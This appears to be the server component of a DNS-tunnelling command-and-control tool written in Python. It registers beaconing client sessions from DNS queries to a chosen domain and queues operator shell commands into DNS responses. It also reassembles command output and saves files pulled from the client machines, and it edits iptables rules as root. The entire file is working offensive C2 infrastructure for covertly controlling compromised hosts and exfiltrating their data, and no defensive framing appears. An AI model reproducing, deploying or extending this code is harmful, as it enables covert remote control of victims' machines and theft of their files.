# === Imports ===
import os
import socket
import subprocess
from base64 import b64decode
from collections import defaultdict
from signal import SIGINT, signal
from threading import Lock, Thread
from time import sleep, time
from typing import Dict, List, Optional, Tuple

from scapy.all import IP  # Needed for haslayer(IP) access on error path

# === Own modules ===
from config import (BIND_INTERFACE, DNS_DOMAIN, DNS_PORT, SESSION_TIMEOUT,
                    SNIFF_INTERFACE)
from protocol import (DNSSniffer, Flags, PacketReassembler,
                      create_dns_response, extract_encoded_data_from_query,
                      get_dns_packet_info, is_dns_query, pack_data,
                      send_dns_packet, unpack_data)


# ---------- helpers (iptables / OS) ----------
def _run(cmd: List[str], *, check: bool = True) -> bool:
    """Run a shell command; return success flag."""
    try:
        subprocess.run(cmd, check=check)
        return True
    except subprocess.CalledProcessError as e:
        print(f"[-] Command failed: {' '.join(cmd)} :: {e}")
    except Exception as e:
        print(f"[-] Command error: {' '.join(cmd)} :: {e}")
    return False


def _iptables_insert(chain: str, proto: str, flag: str, port: int) -> bool:
    """Insert an iptables ACCEPT rule."""
    return _run(["iptables", "-I", chain, "-p", proto, flag, str(port), "-j", "ACCEPT"])


def _iptables_delete(chain: str, proto: str, flag: str, port: int) -> None:
    """Delete an iptables rule if exists (no fail)."""
    _run(["iptables", "-D", chain, "-p", proto, flag, str(port), "-j", "ACCEPT"], check=False)


def _unique_path(dirpath: str, filename: str) -> str:
    """Return a non-colliding filepath by suffixing _N if needed."""
    base, ext = os.path.splitext(filename)
    path = os.path.join(dirpath, filename)
    n = 1
    while os.path.exists(path):
        path = os.path.join(dirpath, f"{base}_{n}{ext}")
        n += 1
    return path


# === DNSServer class ===
class DNSServer:
    """DNS C2 server using DNS queries/responses as transport."""

    def __init__(self) -> None:
        # Sessions & commands
        self.sessions: Dict[int, Dict[str, float | str]] = {}      # sid -> {"ip": str, "last_seen": ts}
        self.command_queue: Dict[int, List[str]] = defaultdict(list)

        # Reassembly & sniffer
        self.reassembler = PacketReassembler()
        self.sniffer = DNSSniffer(filter_str=f"udp and port {DNS_PORT}", interface=SNIFF_INTERFACE)

        # State
        self.running: bool = False
        self.next_session_id: int = 1
        self.dns_sock: Optional[socket.socket] = None
        self.added_rules: List[Tuple[str, int, str]] = []  # [(CHAIN, PORT, dirflag)]

        # Locks
        self.sessions_lock = Lock()
        self.command_queue_lock = Lock()

        # Hook packet handler
        self.sniffer.add_handler(self.packet_handler)

    # ----- lifecycle -----

    def start_listener(self) -> None:
        """Start DNS listener + sniffer (blocking until stop)."""
        print("[+] Starting DNS server...")

        # Best-effort preflight warnings (root, port in use)
        self._preflight_warn()

        # Firewall rules are optional; socket binding is mandatory
        fw_ok = self._setup_iptables()
        sock_ok = self._setup_dns_socket()
        if not sock_ok:
            print("[-] Startup failed; cleaning up")
            if fw_ok:
                self.restore_iptables()
            return
        if not fw_ok:
            print("[!] iptables not available—continuing WITHOUT firewall changes")

        self.running = True

        Thread(target=self._cleanup_loop, daemon=True).start()
        print(f"[+] Listening for DNS packets on {BIND_INTERFACE}:{DNS_PORT} (sniff: {SNIFF_INTERFACE})")

        try:
            # Blocks until stop()
            self.sniffer.start_sniffing()
        except KeyboardInterrupt:
            print("\n[!] Server interrupted by user...")
        except Exception as e:
            print(f"[!] Server error: {e}")
        finally:
            self.stop()
            print("[+] Server listener stopped")

    def stop(self) -> None:
        """Gracefully stop the server."""
        print("[!] Stopping server...")
        self.running = False
        self.sniffer.stop()

        if self.dns_sock:
            try:
                self.dns_sock.close()
                print("[+] DNS socket closed")
            except Exception as e:
                print(f"[-] Error closing DNS socket: {e}")

        self.restore_iptables()

    # ----- networking / system -----

    def _setup_iptables(self) -> bool:
        """Allow UDP traffic on DNS_PORT (track rules for cleanup)."""
        print(f"[+] Setting up iptables rules for UDP/{DNS_PORT}...")
        try:
            ok_in = _iptables_insert("INPUT", "udp", "--dport", DNS_PORT)
            ok_out = _iptables_insert("OUTPUT", "udp", "--sport", DNS_PORT)
        except FileNotFoundError:
            # iptables binary is missing; allow startup without firewall changes
            print("[-] iptables binary not found")
            return False
        except Exception as e:
            # Any other unexpected error—do not crash, just report and continue without rules
            print(f"[-] iptables setup error: {e}")
            return False

        if ok_in:
            self.added_rules.append(("INPUT", DNS_PORT, "--dport"))
        if ok_out:
            self.added_rules.append(("OUTPUT", DNS_PORT, "--sport"))

        if ok_in and ok_out:
            print(f"[+] iptables rules configured for port {DNS_PORT}")
            return True

        print("[-] Failed to setup iptables")
        return False

    def restore_iptables(self) -> None:
        """Remove only the rules previously added."""
        if not self.added_rules:
            return
        print("[+] Removing iptables rules we added...")
        for chain, port, flag in self.added_rules:
            try:
                _iptables_delete(chain, "udp", flag, port)
            except Exception as e:
                print(f"[-] Error removing {chain} rule for port {port}: {e}")
        self.added_rules.clear()
        print("[+] iptables rules cleanup completed")

    def _setup_dns_socket(self) -> bool:
        """Bind a UDP socket to prevent ICMP unreachable responses."""
        try:
            self.dns_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            self.dns_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.dns_sock.bind((BIND_INTERFACE, DNS_PORT))
            print(f"[+] DNS socket bound to {BIND_INTERFACE}:{DNS_PORT}")
            return True
        except Exception as e:
            print(f"[-] Error setting up DNS socket: {e}")
            return False

    # ----- packet path -----
    def packet_handler(self, packet) -> None:
        """Handle incoming DNS packets (queries only, to our domain)."""
        try:
            if not is_dns_query(packet):
                return

            info = get_dns_packet_info(packet)
            if not info or info["dst_port"] != DNS_PORT:
                return

            qname = info["query_name"]
            if not qname or not qname.endswith(DNS_DOMAIN):
                return

            src_ip = info["src_ip"]

            enc = extract_encoded_data_from_query(packet)
            if not enc:
                return

            proto = unpack_data(enc)
            if not proto:
                return

            sid, seq, flg, data = proto

            print(f"[+] DNS query from {src_ip}: session={sid}, seq={seq}, flags={flg}, data_len={len(data)}")

            # Registration (new or reconnect)
            is_reg = bool(flg & Flags.REGISTRATION)
            needs_sid = (is_reg and sid == 0) or (data.startswith(b"BEACON") and sid not in self.sessions)
            if needs_sid:
                new_sid = self._register_client(src_ip)
                reg_flags = Flags.REGISTRATION | Flags.END
                self._send_dns_response(packet, new_sid, 0, reg_flags, f"SESSION_ID:{new_sid}")
                return

            # Mark activity
            with self.sessions_lock:
                if sid in self.sessions:
                    self.sessions[sid]["last_seen"] = time()

            # Reassembly: handle payload (command output / file transfer)
            if not is_reg:
                full = self.reassembler.add_fragment(sid, seq, flg, data)
                if full is not None:
                    # Handle file transfer vs. normal output
                    msg = full if isinstance(full, str) else (full.decode("utf-8", "ignore"))
                    if msg.startswith("FILE_TRANSFER:"):
                        self._handle_file_transfer(sid, msg)
                        return
                    print(f"[+] Complete output from session {sid}:")
                    print(f"    {msg[:600]}..." if len(msg) > 600 else f"    {msg}")

            # Respond with queued command or heartbeat
            with self.command_queue_lock:
                if sid in self.command_queue and self.command_queue[sid]:
                    cmd = self.command_queue[sid].pop(0)
                    self._send_dns_response(packet, sid, 0, 0, cmd)
                else:
                    self._send_dns_response(packet, sid, 0, 0, "HEARTBEAT")

        except Exception as e:
            print(f"[-] Error handling packet: {e}")

    def _send_dns_response(self, orig_packet, sid: int, seq: int, flg: int, data: str | bytes) -> None:
        """Pack and send a DNS response with embedded data."""
        try:
            payload = pack_data(sid, seq, flg, data)
            resp = create_dns_response(orig_packet, payload)
            send_dns_packet(resp)
        except Exception as e:
            try:
                src = orig_packet[IP].src if orig_packet.haslayer(IP) else "unknown"
            except Exception:
                src = "unknown"
            print(f"[-] Error sending response to {src}: {e}")

    # ----- higher-level handlers -----
    def _handle_file_transfer(self, sid: int, file_msg: str) -> None:
        """Handle 'FILE_TRANSFER:filename:size:base64data' message."""
        try:
            parts = file_msg.split(":", 3)
            if len(parts) != 4:
                print(f"[-] Invalid file transfer format from session {sid}")
                return

            _, fname, fsize, b64 = parts
            print(f"[+] Receiving file from session {sid}: {fname} ({fsize} bytes)")

            try:
                data = b64decode(b64)
            except Exception as e:
                print(f"[-] Error decoding file data: {e}")
                return

            dst_dir = "downloads"
            os.makedirs(dst_dir, exist_ok=True)
            path = _unique_path(dst_dir, fname)

            with open(path, "wb") as f:
                f.write(data)

            actual = len(data)
            print(f"[+] File saved as: {path}")
            print(f"[+] File size: {actual} bytes (expected: {fsize})")
            if str(actual) != fsize:
                print("[!] Warning: File size mismatch!")

        except Exception as e:
            print(f"[-] Error handling file transfer from session {sid}: {e}")

    def _register_client(self, ip: str) -> int:
        """Register a new client and assign session ID."""
        sid = self.next_session_id
        self.next_session_id += 1
        with self.sessions_lock:
            self.sessions[sid] = {"ip": ip, "last_seen": time()}
        print(f"[+] Registered new client {ip} with session ID {sid}")
        return sid

    def _preflight_warn(self) -> None:
        """Best-effort preflight warnings: root privileges and UDP/53 availability."""
        try:
            # Warn if not running as root (raw sniffing + iptables usually require root)
            if os.geteuid() != 0:
                print("[!] Warning: not running as root—raw sniffing and iptables may fail")

            # Warn if UDP/53 appears to be in use by another process (e.g., systemd-resolved, dnsmasq, avahi on 53)
            out = subprocess.check_output(["ss", "-u", "-lpn"], stderr=subprocess.STDOUT).decode("utf-8", "ignore")
            # Basic check; avoids strict parsing to keep this best-effort
            if f":{DNS_PORT} " in out or f":{DNS_PORT}\n" in out:
                print(f"[!] Warning: UDP/{DNS_PORT} appears busy. Consider stopping the conflicting service or using another port.")
        except Exception:
            # Preflight warnings are best-effort—never block startup because of them
            pass

    # ----- CLI API -----
    def queue_command(self, sid: int, cmd_str: str) -> bool:
        """Queue a command for a specific session."""
        with self.sessions_lock:
            if sid not in self.sessions:
                print(f"[-] Session {sid} not found")
                return False
        with self.command_queue_lock:
            self.command_queue[sid].append(cmd_str)
        print(f"[+] Queued command for session {sid}: {cmd_str}")
        return True

    def list_sessions(self) -> None:
        """Print all active sessions (age + queued commands)."""
        print("\n=== Active Sessions ===")
        with self.sessions_lock:
            if not self.sessions:
                print("No active sessions")
                return
            snapshot = dict(self.sessions)
        with self.command_queue_lock:
            for sid, info in snapshot.items():
                age = time() - info["last_seen"]
                queued = len(self.command_queue[sid])
                print(f"Session {sid}: {info['ip']}, last seen {age:.1f}s ago, {queued} queued commands")

    # ----- maintenance -----
    def _cleanup_loop(self) -> None:
        """Periodic cleanup of expired sessions + reassembler."""
        while self.running:
            try:
                now = time()
                expired: List[int] = []
                with self.sessions_lock:
                    for sid, info in self.sessions.items():
                        if now - info["last_seen"] > SESSION_TIMEOUT:
                            expired.append(sid)

                if expired:
                    with self.sessions_lock, self.command_queue_lock:
                        for sid in expired:
                            if sid in self.sessions:
                                print(f"[!] Session {sid} expired")
                                del self.sessions[sid]
                            if sid in self.command_queue:
                                del self.command_queue[sid]

                self.reassembler.cleanup_expired()
                sleep(60)  # run every minute
            except Exception as e:
                print(f"[-] Cleanup error: {e}")


# ---------- signal / main ----------
server_instance: Optional[DNSServer] = None


def _signal_handler(signum, frame) -> None:
    """Handle Ctrl+C gracefully."""
    print("\n[!] Interrupt signal received...")
    if server_instance:
        server_instance.stop()
    exit(0)


def main() -> None:
    """Main server entrypoint with simple CLI."""
    global server_instance
    print("=== DNS C&C Server ===")
    print("Note: Requires root privileges to sniff and modify iptables\n")

    signal(SIGINT, _signal_handler)

    server_instance = DNSServer()
    t = Thread(target=server_instance.start_listener, daemon=True)
    t.start()

    # Give server time to start
    try:
        print("[+] Waiting for server to initialize...")
        sleep(1)
    except KeyboardInterrupt:
        print("\n[!] Interrupted during startup, shutting down...")
        server_instance.stop()
        return

    print("Commands:")
    print("  list                    - List active sessions")
    print("  cmd <session> <cmd>     - Send command to session")
    print("  upload <session> <file> - Request file from client")
    print("  quit                    - Shutdown server\n")

    try:
        while server_instance.running and t.is_alive():
            try:
                line = input("> ").strip()
                if not line:
                    continue

                parts = line.split(" ", 2)
                cmd = parts[0].lower()

                if cmd in {"quit", "exit", "q"}:
                    break
                if cmd == "list":
                    server_instance.list_sessions()
                elif cmd == "cmd" and len(parts) >= 3:
                    try:
                        sid = int(parts[1])
                        server_instance.queue_command(sid, parts[2])
                    except ValueError:
                        print("[-] Invalid session ID")
                elif cmd == "upload" and len(parts) >= 3:
                    try:
                        sid = int(parts[1])
                        fp = parts[2]
                        server_instance.queue_command(sid, f"upload {fp}")
                        print(f"[+] Requested file '{fp}' from session {sid}")
                    except ValueError:
                        print("[-] Invalid session ID")
                elif cmd == "help":
                    print("Commands: list, cmd <session> <command>, upload <session> <file>, quit")
                else:
                    print("[-] Unknown command. Type 'help' for available commands.")
            except (KeyboardInterrupt, EOFError):
                print("\n[!] Interrupt/EOF received...")
                break
            except Exception as e:
                print(f"[-] Command error: {e}")
    finally:
        print("[!] Shutting down server...")
        server_instance.stop()
        print("[!] Server shutdown complete")


if __name__ == "__main__":
    # Root is required for raw packet sniffing and iptables modification
    if os.geteuid() != 0:
        print("[-] This script requires root privileges to sniff packets and modify iptables")
        print("    Run with: sudo python3 server.py")
        exit(1)
    main()
